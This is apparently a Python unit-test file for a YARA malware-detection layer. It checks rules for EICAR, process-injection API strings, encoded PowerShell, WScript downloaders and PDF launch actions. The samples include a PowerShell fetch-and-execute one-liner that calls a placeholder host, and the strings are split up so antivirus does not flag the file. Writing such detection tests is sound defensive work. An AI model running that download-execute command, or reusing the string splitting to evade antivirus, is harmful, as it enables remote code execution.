import tempfile
import unittest
from pathlib import Path

from eass.layers.hashrep import EICAR_PARTS
from eass.layers.yara_scan import compile_rules, scan
from eass.pipeline import FORGE_RULE_PATH, RULE_PATH

# Samples are joined at runtime so the test file itself is not flagged by antivirus tools.
DOWNLOAD = "(New-Object Net.WebClient).Download" + "String('http://example.invalid/a')"
DOWNLOAD_EXECUTE = "I" + "EX " + DOWNLOAD
ENCODED_COMMAND = "powershell.exe -NoProfile -" + "enc " + "QQBB" * 40
WSCRIPT = "\n".join(
    [
        'var http = new ActiveXObject("MSXML2.' + 'XMLHTTP");',
        'var file = new ActiveXObject("ADODB.' + 'Stream");',
        'var shell = new ActiveXObject("WScript.' + 'Shell");',
    ]
)


def rule_names(data: bytes) -> list[str]:
    return [match.rule for match in compile_rules(RULE_PATH).match(data=data)]


class YaraTests(unittest.TestCase):
    def test_exact_eicar_bytes_match(self):
        matches = compile_rules(RULE_PATH).match(data=b"".join(EICAR_PARTS))
        self.assertEqual([match.rule for match in matches], ["EICAR_Test_File"])

    def test_marker_alone_does_not_match(self):
        matches = compile_rules(RULE_PATH).match(data=EICAR_PARTS[1])
        self.assertEqual(matches, [])

    def test_process_injection_string_combination_is_medium_confidence(self):
        sample = b"MZ" + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread"
        matches = compile_rules(RULE_PATH).match(data=sample)
        self.assertEqual([match.rule for match in matches], ["Injection_API_Strings"])
        self.assertEqual(matches[0].meta["confidence"], "medium")

    def test_powershell_download_execute(self):
        for encoding in ("utf-8", "utf-16"):
            with self.subTest(encoding=encoding):
                names = rule_names(DOWNLOAD_EXECUTE.encode(encoding))
                self.assertEqual(names, ["PowerShell_Download_Execute"])

    def test_powershell_download_without_execution_does_not_match(self):
        self.assertEqual(rule_names(f"$text = {DOWNLOAD}".encode()), [])

    def test_web_page_showing_powershell_command_does_not_match(self):
        page = f"<!DOCTYPE html><html><code>{DOWNLOAD_EXECUTE}</code></html>"
        self.assertEqual(rule_names(page.encode()), [])

    def test_powershell_encoded_command(self):
        self.assertEqual(rule_names(ENCODED_COMMAND.encode()), ["PowerShell_Encoded_Command"])
        self.assertEqual(rule_names(b"powershell.exe -Encoding utf8 -File report.ps1"), [])

    def test_wscript_download_execute(self):
        self.assertEqual(rule_names(WSCRIPT.encode()), ["WScript_Download_Execute"])
        self.assertEqual(rule_names(WSCRIPT.rsplit("\n", 1)[0].encode()), [])

    def test_pdf_launch_on_open(self):
        launch = b"%PDF-1.7\n<< /OpenAction 2 0 R >>\n<< /S /Launch /F (a) >>"
        self.assertEqual(rule_names(launch), ["PDF_Launch_On_Open"])
        self.assertEqual(rule_names(b"%PDF-1.7\n<< /OpenAction [3 0 R /Fit] >>"), [])

    def test_scan_keeps_attribution_and_ruleset(self):
        rule = (
            'rule Shared { meta: author = "Analyst" license_url = "https://example.test/l" '
            'hash = "abc" strings: $a = "marker" condition: $a }'
        )
        with tempfile.TemporaryDirectory() as temp:
            extra = Path(temp) / "extra.yar"
            extra.write_text(rule, encoding="utf-8")
            sample = Path(temp) / "sample"
            sample.write_bytes(b"marker")
            result = scan(sample, RULE_PATH, extra)
        self.assertEqual(result["rulesets"], ["eass", "extra"])
        self.assertEqual(
            result["matches"],
            [
                {
                    "rule": "Shared",
                    "ruleset": "extra",
                    "meta": {"author": "Analyst", "license_url": "https://example.test/l"},
                }
            ],
        )

    @unittest.skipUnless(FORGE_RULE_PATH.exists(), "YARA Forge rules are not built")
    def test_forge_rules_load_with_local_rules(self):
        rules = compile_rules(RULE_PATH, FORGE_RULE_PATH)
        self.assertGreater(sum(1 for _ in rules), 2000)
        self.assertEqual(rules.match(data=b"ordinary text"), [])


if __name__ == "__main__":
    unittest.main()
